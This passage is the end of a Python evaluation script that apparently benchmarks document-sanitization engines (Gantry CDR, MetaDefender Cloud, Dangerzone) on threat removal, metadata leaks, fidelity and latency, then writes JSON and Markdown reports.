            row["gantry"] = run_gantry_cdr(args.gantry_url, c, outputs_dir, ctx, args.gantry_latency_repeats)
        if not args.skip_metadefender:
            if c["sha256"] in prior:
                row["metadefender_cloud"] = dict(prior[c["sha256"]], cached=True)
            else:
                row["metadefender_cloud"] = run_metadefender_cloud(c, outputs_dir, ctx, args.mdc_rule)
        if not args.skip_dangerzone:
            row["dangerzone"] = run_dangerzone(c, outputs_dir, ctx, ocr=not args.dz_no_ocr)
        for e in ENGINES:
            if e in row and isinstance(row[e], dict):
                row[e]["audit"] = strip_private(row[e].get("audit"))
                a = row[e]["audit"]
                brief = {k: row[e].get(k) for k in ("status", "latency_ms")}
                if a:
                    brief.update(active=a["active_threats"], residual=len(a["residual_hygiene"]),
                                 leaks=len(a["metadata_leaks"]), lost=a["benign_features_lost"],
                                 vis=a["visual_similarity_pct"], txt=a["text_recall_pct"])
                print(f"  {e}: {json.dumps(brief)[:400]}", flush=True)
        rows.append(row)

    summary = summarize(rows)
    report = {
        "timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "tools": {"qpdf": HAS_QPDF, "pdfinfo": HAS_PDFINFO, "pdftotext": HAS_PDFTOTEXT, "pdftoppm": HAS_PDFTOPPM,
                  "exiftool": HAS_EXIFTOOL, "oletools": HAS_OLETOOLS, "soffice": HAS_SOFFICE, "rsvg": HAS_RSVG,
                  "dangerzone": DANGERZONE_CLI},
        "config": {"mdc_rule": args.mdc_rule, "dangerzone_ocr": not args.dz_no_ocr,
                   "gantry_latency_repeats": args.gantry_latency_repeats, "vba_sample": VBA_SAMPLE_URL},
        "latency_caveats": LATENCY_CAVEATS,
        "fairness_notes": BIAS_NOTES,
        "summary": summary,
        "cases": rows,
    }
    args.out_json.write_text(json.dumps(report, indent=2, default=str), encoding="utf-8")
    md = args.out_json.with_suffix(".md")
    md.write_text(markdown(rows, summary), encoding="utf-8")
    print(f"\n[done] {args.out_json}\n[done] {md}", flush=True)
    return 0


if __name__ == "__main__":
    if _IS_PYPDF_WORKER:
        raise SystemExit(_pypdf_worker(int(sys.argv[2]), sys.argv[3] if len(sys.argv) > 3 else ""))
    raise SystemExit(main())
